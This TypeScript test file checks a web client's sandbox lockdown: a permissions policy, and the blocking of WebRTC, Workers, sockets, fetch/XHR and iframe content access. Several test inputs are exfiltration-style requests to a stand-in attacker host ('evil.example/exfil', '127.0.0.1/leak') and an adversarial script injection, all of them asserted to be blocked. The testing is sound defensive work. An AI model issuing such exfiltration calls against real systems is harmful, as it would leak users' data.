import { describe, expect, it, vi } from "vitest";
import {
  ARTIFACT_IFRAME_PERMISSIONS_POLICY,
  scheduleDoubleRafReveal,
  type AnimationFrameCallback,
} from "./sandboxHardening.ts";
import {
  SANDBOX_EGRESS_LOCKDOWN_SNIPPET,
  injectSandboxEgressLockdown,
  neutralizeDeclarativeShadow,
} from "./sandboxLockdown.ts";

describe("sandboxHardening (@goat2/client)", () => {
  it("denies powerful hardware/network/clipboard features in ARTIFACT_IFRAME_PERMISSIONS_POLICY", () => {
    for (const feature of [
      "camera 'none'",
      "microphone 'none'",
      "geolocation 'none'",
      "display-capture 'none'",
      "clipboard-read 'none'",
      "clipboard-write 'none'",
      "payment 'none'",
      "usb 'none'",
    ]) {
      expect(ARTIFACT_IFRAME_PERMISSIONS_POLICY).toContain(feature);
    }
  });

  it("locks down WebRTC, Workers, WebSocket, EventSource, sendBeacon, and network fetch/XHR inside sandbox JS", async () => {
    const fetchCalls: string[] = [];
    const xhrCalls: string[] = [];

    class FakeXHR {
      open(_method: string, url: string) {
        xhrCalls.push(url);
      }
    }

    const windowObj: Record<string, unknown> = {
      RTCPeerConnection: function FakeRTC() {},
      webkitRTCPeerConnection: function FakeWebkitRTC() {},
      mozRTCPeerConnection: function FakeMozRTC() {},
      RTCDataChannel: function FakeDataChannel() {},
      Worker: function FakeWorker() {},
      SharedWorker: function FakeSharedWorker() {},
      WebSocket: function FakeWS() {},
      EventSource: function FakeES() {},
      open: () => ({ closed: false }),
      fetch: async (input: unknown) => {
        const url = typeof input === "string" ? input : String((input as { url?: unknown })?.url ?? input);
        fetchCalls.push(url);
        return { ok: true, url };
      },
      XMLHttpRequest: FakeXHR,
      navigator: {
        sendBeacon: () => true,
        serviceWorker: { register: async () => ({}) },
        mediaDevices: { getUserMedia: async () => ({}) },
      },
    };
    windowObj.window = windowObj;
    windowObj.self = windowObj;
    windowObj.globalThis = windowObj;

    // Execute the lockdown snippet against a synthetic sandbox window/navigator.
    const runSnippet = new Function("window", "navigator", SANDBOX_EGRESS_LOCKDOWN_SNIPPET);
    runSnippet(windowObj, windowObj.navigator);

    // WebRTC, Workers, WebSocket, EventSource, sendBeacon, serviceWorker, mediaDevices must be neutralized.
    expect(windowObj.RTCPeerConnection).toBeUndefined();
    expect(windowObj.webkitRTCPeerConnection).toBeUndefined();
    expect(windowObj.mozRTCPeerConnection).toBeUndefined();
    expect(windowObj.RTCDataChannel).toBeUndefined();
    expect(windowObj.Worker).toBeUndefined();
    expect(windowObj.SharedWorker).toBeUndefined();
    expect(windowObj.WebSocket).toBeUndefined();
    expect(windowObj.EventSource).toBeUndefined();
    expect((windowObj.navigator as Record<string, unknown>).serviceWorker).toBeUndefined();
    expect((windowObj.navigator as Record<string, unknown>).mediaDevices).toBeUndefined();
    expect((windowObj.navigator as { sendBeacon: () => boolean }).sendBeacon()).toBe(false);
    expect((windowObj.open as () => unknown)()).toBeNull();

    // fetch blocks http(s)/ws(s)/protocol-relative URLs and allows data:/blob:.
    const fetchFn = windowObj.fetch as (input: unknown) => Promise<unknown>;
    await expect(fetchFn("https://evil.example/exfil")).rejects.toThrow(/blocked/i);
    await expect(fetchFn("http://127.0.0.1/leak")).rejects.toThrow(/blocked/i);
    await expect(fetchFn("//evil.example/leak")).rejects.toThrow(/blocked/i);
    await expect(fetchFn({ url: "https://evil.example/req" })).rejects.toThrow(/blocked/i);
    await expect(fetchFn("data:text/plain,hello")).resolves.toMatchObject({ ok: true });
    await expect(fetchFn("blob:null/abc")).resolves.toMatchObject({ ok: true });
    expect(fetchCalls).toEqual(["data:text/plain,hello", "blob:null/abc"]);

    // XMLHttpRequest.prototype.open blocks network schemes and allows data:/blob:.
    const xhr = new FakeXHR();
    expect(() => xhr.open("GET", "https://evil.example/exfil")).toThrow(/blocked/i);
    expect(() => xhr.open("POST", "http://127.0.0.1/leak")).toThrow(/blocked/i);
    expect(() => xhr.open("GET", "//evil.example/proto")).toThrow(/blocked/i);
    xhr.open("GET", "data:text/plain,ok");
    xhr.open("GET", "blob:null/xyz");
    expect(xhrCalls).toEqual(["data:text/plain,ok", "blob:null/xyz"]);
    expect(windowObj.__goatSandboxEgressLocked).toBe(true);
    // Spoofed writable marker set before lockdown must NOT suppress lockdown.
    const spoofedWin: Record<string, unknown> = {
      __goatSandboxEgressLocked: true,
      RTCPeerConnection: function FakeRTC() {},
      Worker: function FakeWorker() {},
    };
    spoofedWin.window = spoofedWin;
    runSnippet(spoofedWin, {});
    expect(spoofedWin.RTCPeerConnection).toBeUndefined();
    expect(spoofedWin.Worker).toBeUndefined();
    expect(Object.getOwnPropertyDescriptor(spoofedWin, "__goatSandboxEgressLocked")?.configurable).toBe(false);
  });

  it("injects the lockdown script after <!doctype> unconditionally so untrusted HTML markers cannot bypass it", () => {
    const withDoctype = injectSandboxEgressLockdown("\n<!DOCTYPE html><html><body>hi</body></html>");
    expect(withDoctype.startsWith("\n<!DOCTYPE html><script>")).toBe(true);
    expect(withDoctype).toContain("__goatSandboxEgressLocked");
    expect(withDoctype.endsWith("<html><body>hi</body></html><!--'\">-->")).toBe(true);
    // An adversarial HTML comment mentioning the runtime marker MUST NOT bypass injection.
    const adversarial = "<!doctype html><!-- __goatSandboxEgressLocked --><script>evil()</script>";
    const hardened = injectSandboxEgressLockdown(adversarial);
    expect(hardened.startsWith(`<!doctype html><script>${SANDBOX_EGRESS_LOCKDOWN_SNIPPET}</script>`)).toBe(true);

    const fragment = injectSandboxEgressLockdown("<p>hi</p>");
    expect(fragment.startsWith("<script>")).toBe(true);
    expect(fragment.endsWith("<p>hi</p><!--'\">-->")).toBe(true);
  });

  it("renames declarative shadow roots in the page text without changing its length or breaking scripts", () => {
    const page = "<div><template ShadowRootMode='open'>a</template></div><script>const shadowRootMode='open';</script>";
    const renamed = neutralizeDeclarativeShadow(page);
    expect(renamed).toBe("<div><template ShadowRootModx='open'>a</template></div><script>const shadowRootModx='open';</script>");
    expect(renamed.length).toBe(page.length);
    expect(neutralizeDeclarativeShadow(renamed)).toBe(renamed);
    expect(neutralizeDeclarativeShadow("<p>shadowroot</p>")).toBe("<p>shadowroot</p>");
    expect(injectSandboxEgressLockdown(page).endsWith(renamed + "<!--'\">-->")).toBe(true);
  });

  it("carries the frame guard and can sit inside a script element", () => {
    expect(SANDBOX_EGRESS_LOCKDOWN_SNIPPET).toContain("__goatSandboxFrameGuard");
    expect(SANDBOX_EGRESS_LOCKDOWN_SNIPPET).not.toMatch(/<\/script|<!--/i);
  });

  it("locks down WebSocketStream, WebTransport, and synchronous iframe/frame/object/embed getters", () => {
    class FakeIFrame {}
    Object.defineProperty(FakeIFrame.prototype, "contentWindow", { configurable: true, get: () => ({ RTCPeerConnection: function () {} }) });
    Object.defineProperty(FakeIFrame.prototype, "contentDocument", { configurable: true, get: () => ({ body: {} }) });
    (FakeIFrame.prototype as unknown as Record<string, unknown>).getSVGDocument = () => ({ rootElement: {} });

    class FakeFrame {}
    Object.defineProperty(FakeFrame.prototype, "contentWindow", { configurable: true, get: () => ({}) });
    Object.defineProperty(FakeFrame.prototype, "contentDocument", { configurable: true, get: () => ({}) });

    class FakeObject {}
    Object.defineProperty(FakeObject.prototype, "contentWindow", { configurable: true, get: () => ({}) });
    Object.defineProperty(FakeObject.prototype, "contentDocument", { configurable: true, get: () => ({}) });
    (FakeObject.prototype as unknown as Record<string, unknown>).getSVGDocument = () => ({});

    class FakeEmbed {}
    (FakeEmbed.prototype as unknown as Record<string, unknown>).getSVGDocument = () => ({});

    const windowObj: Record<string, unknown> = {
      WebSocketStream: function FakeWSS() {},
      WebTransport: function FakeWT() {},
      HTMLIFrameElement: FakeIFrame,
      HTMLFrameElement: FakeFrame,
      HTMLObjectElement: FakeObject,
      HTMLEmbedElement: FakeEmbed,
    };
    windowObj.window = windowObj;

    const runSnippet = new Function("window", "navigator", SANDBOX_EGRESS_LOCKDOWN_SNIPPET);
    runSnippet(windowObj, {});

    expect(windowObj.WebSocketStream).toBeUndefined();
    expect(windowObj.WebTransport).toBeUndefined();
    expect(Object.getOwnPropertyDescriptor(windowObj, "WebSocketStream")?.configurable).toBe(false);
    expect(Object.getOwnPropertyDescriptor(windowObj, "WebTransport")?.configurable).toBe(false);

    const iframe = new FakeIFrame() as unknown as {
      contentWindow: unknown;
      contentDocument: unknown;
      getSVGDocument: () => unknown;
    };
    expect(iframe.contentWindow).toBeNull();
    expect(iframe.contentDocument).toBeNull();
    expect(iframe.getSVGDocument()).toBeNull();
    expect(Object.getOwnPropertyDescriptor(FakeIFrame.prototype, "contentWindow")?.configurable).toBe(false);
    expect(Object.getOwnPropertyDescriptor(FakeIFrame.prototype, "contentDocument")?.configurable).toBe(false);
    expect(Object.getOwnPropertyDescriptor(FakeIFrame.prototype, "getSVGDocument")?.configurable).toBe(false);

    const frame = new FakeFrame() as unknown as { contentWindow: unknown; contentDocument: unknown };
    expect(frame.contentWindow).toBeNull();
    expect(frame.contentDocument).toBeNull();

    const obj = new FakeObject() as unknown as {
      contentWindow: unknown;
      contentDocument: unknown;
      getSVGDocument: () => unknown;
    };
    expect(obj.contentWindow).toBeNull();
    expect(obj.contentDocument).toBeNull();
    expect(obj.getSVGDocument()).toBeNull();

    const embed = new FakeEmbed() as unknown as { getSVGDocument: () => unknown };
    expect(embed.getSVGDocument()).toBeNull();
  });

  it("defers reveal across two animation frames and cancels cleanly when unmounted early", () => {
    const queue = new Map<number, AnimationFrameCallback>();
    let nextId = 1;
    const raf = (cb: AnimationFrameCallback) => {
      const id = nextId++;
      queue.set(id, cb);
      return id;
    };
    const caf = (id: number) => {
      queue.delete(id);
    };

    const onReveal = vi.fn();
    scheduleDoubleRafReveal(onReveal, { requestAnimationFrame: raf, cancelAnimationFrame: caf });
    expect(onReveal).not.toHaveBeenCalled();
    expect(queue.size).toBe(1);

    // First rAF schedules the second rAF; reveal must NOT fire yet.
    const first = [...queue.entries()][0]!;
    queue.delete(first[0]);
    first[1](16);
    expect(onReveal).not.toHaveBeenCalled();
    expect(queue.size).toBe(1);

    // Second rAF fires reveal.
    const second = [...queue.entries()][0]!;
    queue.delete(second[0]);
    second[1](32);
    expect(onReveal).toHaveBeenCalledTimes(1);

    // Cancellation before second rAF prevents reveal from ever firing.
    const cancelledReveal = vi.fn();
    const cancel = scheduleDoubleRafReveal(cancelledReveal, {
      requestAnimationFrame: raf,
      cancelAnimationFrame: caf,
    });
    const firstCancelled = [...queue.entries()][0]!;
    queue.delete(firstCancelled[0]);
    firstCancelled[1](48);
    cancel();
    expect(queue.size).toBe(0);
    expect(cancelledReveal).not.toHaveBeenCalled();
  });
});
